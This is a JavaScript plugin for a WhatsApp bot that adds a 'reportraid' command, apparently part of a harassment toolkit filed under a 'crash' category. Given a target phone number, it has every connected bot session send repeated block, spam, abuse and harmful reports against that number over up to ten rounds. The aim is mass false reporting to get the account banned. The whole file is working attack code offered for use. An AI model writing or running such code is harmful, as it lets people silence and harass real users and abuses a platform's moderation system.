// plugins/reportraid.js
const { cmd } = require('../rizoo');
const { delay } = require('@whiskeysockets/baileys');

function getConnected() {
    if (typeof global !== 'undefined' && global.activeSockets instanceof Map) {
        const out = [];
        for (const [num, sock] of global.activeSockets.entries()) {
            if (sock && sock.user && typeof sock.query === 'function') out.push({ number: num, sock });
        }
        return out;
    }
    return [];
}

async function sendReport(sock, targetJid, type) {
    await sock.query({
        tag: 'iq',
        attrs: { type: 'set', xmlns: 'w:comms:report', to: 's.whatsapp.net' },
        content: [{ tag: 'report', attrs: { jid: targetJid, type } }],
    });
}

const REPORT_TYPES = ['block', 'spam', 'abuse', 'harmful'];

cmd({
    pattern: 'reportraid',
    alias: ['raidreport', 'multireport'],
    desc: 'Saare sessions se multi-type reports (block + spam + abuse + harmful) multiple rounds',
    category: 'crash',
    react: '🚩',
    use: '.reportraid 923XXXXXXXXX [rounds]',
    filename: __filename,
}, async (conn, mek, m, ctx) => {
    const { from, args, reply, isOwner } = ctx;
    if (!isOwner) return reply('⛔ Yeh command sirf owner ke liye hai.');

    const target = (args[0] || '').replace(/[^0-9]/g, '');
    const rounds = Math.max(1, Math.min(parseInt(args[1], 10) || 3, 10));

    if (!target || target.length < 10 || target.length > 15) {
        return reply(
            `🪧 ☇ *Format galat hai*\n\n` +
            `*Use:* \`.reportraid 923XXXXXXXXX [rounds]\`\n` +
            `*Example:* \`.reportraid 923001234567 3\``
        );
    }

    const targetJid = `${target}@s.whatsapp.net`;
    const sessions = getConnected();
    if (sessions.length === 0) return reply('❌ ☇ Koi bhi session connected nahi hai.');

    const statusMsg = await conn.sendMessage(from, {
        text:
            `🚩 *REPORTRAID START*\n\n` +
            `╭┈───〔 🚩 *REPORT RAID* 〕┈───⊷\n` +
            `┋⋄ ➠ Target: ${target}\n` +
            `┋⋄ ➠ Sessions: ${sessions.length}\n` +
            `┋⋄ ➠ Rounds: ${rounds}\n` +
            `┋⋄ ➠ Types: ${REPORT_TYPES.join(', ')}\n` +
            `╰─────────────────────⊷\n\n` +
            `⏳ Processing... please wait.`
    }, { quoted: mek });

    let ok = 0, fail = 0;

    for (let round = 0; round < rounds; round++) {
        await Promise.allSettled(sessions.map(async ({ sock }) => {
            for (const type of REPORT_TYPES) {
                try {
                    await sendReport(sock, targetJid, type);
                    ok++;
                } catch (_) { fail++; }
                await delay(250);
            }
        }));
        await delay(800);
    }

    const summary =
        `╭┈───〔 ✅ *REPORTRAID DONE* 〕┈───⊷\n` +
        `┋⋄ ➠ Target: ${target}\n` +
        `┋⋄ ➠ Sessions: ${sessions.length}\n` +
        `┋⋄ ➠ Rounds: ${rounds}\n` +
        `┋⋄ ➠ Types × Rounds: ${REPORT_TYPES.length * rounds}\n` +
        `┋⋄ ➠ Total Reports Sent: ${ok} ✓ | ${fail} ✗\n` +
        `╰─────────────────────⊷`;

    try {
        await conn.sendMessage(from, { text: summary, edit: statusMsg.key });
    } catch (_) {
        await conn.sendMessage(from, { text: summary });
    }
});